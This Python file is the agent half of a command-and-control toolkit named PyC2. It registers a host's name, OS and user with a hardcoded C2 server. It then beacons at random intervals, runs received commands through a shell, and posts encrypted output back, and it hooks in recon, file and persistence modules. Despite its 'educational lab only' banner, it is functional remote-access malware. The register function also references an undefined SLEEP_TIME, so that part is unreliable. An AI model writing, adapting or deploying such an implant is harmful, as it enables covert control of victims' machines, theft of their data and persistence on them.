#!/usr/bin/env python3
"""
PyC2 Agent
Calls back to C2 server, executes commands, returns results.
FOR EDUCATIONAL USE IN AUTHORIZED LAB ENVIRONMENTS ONLY
"""

import os
import sys
import uuid
import time
import platform
import socket
import subprocess
import requests
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.recon       import run_recon
from modules.file_ops    import run_file_ops
from modules.persistence import run_persistence
from modules.crypto import encrypt, decrypt

# ══════════════════════════════════════════════════════════════
#  CONFIG — change C2_SERVER to your Kali IP
# ══════════════════════════════════════════════════════════════
C2_SERVER  = "http://192.168.159.130:8080"  # ← Your Kali IP here
import random
SLEEP_MIN = 3 # mininum seconds between beacons
SLEEP_MAX = 8 # maximum seconds between beacons 
AGENT_ID   = str(uuid.uuid4())[:12]

# ── Gather system info ────────────────────────────────────────
def get_sysinfo():
    return {
        "agent_id": AGENT_ID,
        "hostname": socket.gethostname(),
        "os":       platform.system() + " " + platform.release(),
        "username": os.getenv("USER") or os.getenv("USERNAME") or "unknown"
    }

# ── Register with C2 server ───────────────────────────────────
def register():
    while True:
        try:
            info = get_sysinfo()
            r = requests.post(f"{C2_SERVER}/register",
                              json=info, timeout=10)
            if r.status_code == 200:
                print(f"[+] Registered with C2 | Agent ID: {AGENT_ID}")
                return True
        except Exception as e:
            print(f"[-] C2 unreachable, retrying in {SLEEP_TIME}s: {e}")
        time.sleep(SLEEP_TIME)

# ── Execute a shell command ───────────────────────────────────
def execute_command(command):
    try:
        # ── Check module commands first ───────────────────────
        recon_result = run_recon(command)
        if recon_result is not None:
            return recon_result

        file_result = run_file_ops(command)
        if file_result is not None:
            return file_result

        persist_result = run_persistence(command)
        if persist_result is not None:
            return persist_result

        # ── Built-in commands ─────────────────────────────────
        if command.startswith("cd "):
            path = command[3:].strip()
            os.chdir(path)
            return f"[+] Changed directory to: {os.getcwd()}"

        if command == "pwd":
            return os.getcwd()

        if command == "sysinfo":
            info = get_sysinfo()
            return "\n".join([f"{k}: {v}" for k, v in info.items()])

        # ── Shell command ─────────────────────────────────────
        result = subprocess.run(
            command, shell=True,
            capture_output=True, text=True, timeout=30
        )
        output = result.stdout + result.stderr
        return output.strip() if output.strip() else "[+] Command executed (no output)"

    except subprocess.TimeoutExpired:
        return "[-] Command timed out after 30 seconds"
    except Exception as e:
        return f"[-] Error: {str(e)}"

# ── Send result back to C2 ────────────────────────────────────
def send_result(cmd_id, output, encrypted=False):
    try:
        requests.post(f"{C2_SERVER}/result", json={
            "agent_id":  AGENT_ID,
            "cmd_id":    cmd_id,
            "output":    output,
            "encrypted": encrypted
        }, timeout=10)
    except Exception as e:
        print(f"[-] Failed to send result: {e}")

# ── Main beacon loop ──────────────────────────────────────────
def beacon():
    print(f"[*] Starting beacon loop (interval: {SLEEP_MIN}-{SLEEP_MAX}s)")
    while True:
        try:
            r = requests.post(f"{C2_SERVER}/checkin",
                              json={"agent_id": AGENT_ID}, timeout=10)
            if r.status_code == 200:
                data = r.json()

                if data["status"] == "task":
                    cmd_id    = data["cmd_id"]
                    encrypted = data.get("encrypted", False)
                    command   = data["command"]

                    # Decrypt command if encrypted
                    if encrypted:
                        command = decrypt(command)

                    print(f"[+] Received command [{cmd_id}]: {command}")
                    output = execute_command(command)

                    # Encrypt output before sending back
                    send_result(cmd_id, encrypt(output), encrypted=True)

                elif data["status"] == "idle":
                    pass  # No task, keep beaconing silently

        except Exception as e:
            print(f"[-] Beacon error: {e}")

        sleep_interval = random.randint(SLEEP_MIN, SLEEP_MAX)
        time.sleep(sleep_interval)

# ── Entry point ───────────────────────────────────────────────
if __name__ == "__main__":
    print(f"[*] PyC2 Agent starting | ID: {AGENT_ID}")
    try:
        register()
        beacon()
    except KeyboardInterrupt:
        print(f"\n[*] Agent stopped by operator")
